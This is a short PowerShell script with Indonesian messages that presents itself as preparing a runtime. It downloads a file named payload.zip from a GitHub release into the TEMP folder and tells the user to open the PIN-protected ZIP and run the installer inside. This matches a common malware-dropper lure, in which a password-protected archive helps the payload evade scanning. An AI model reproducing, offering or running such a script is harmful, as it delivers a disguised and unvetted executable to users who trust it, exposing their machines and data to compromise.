$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-68.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/kwame-one/peroxy-68/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
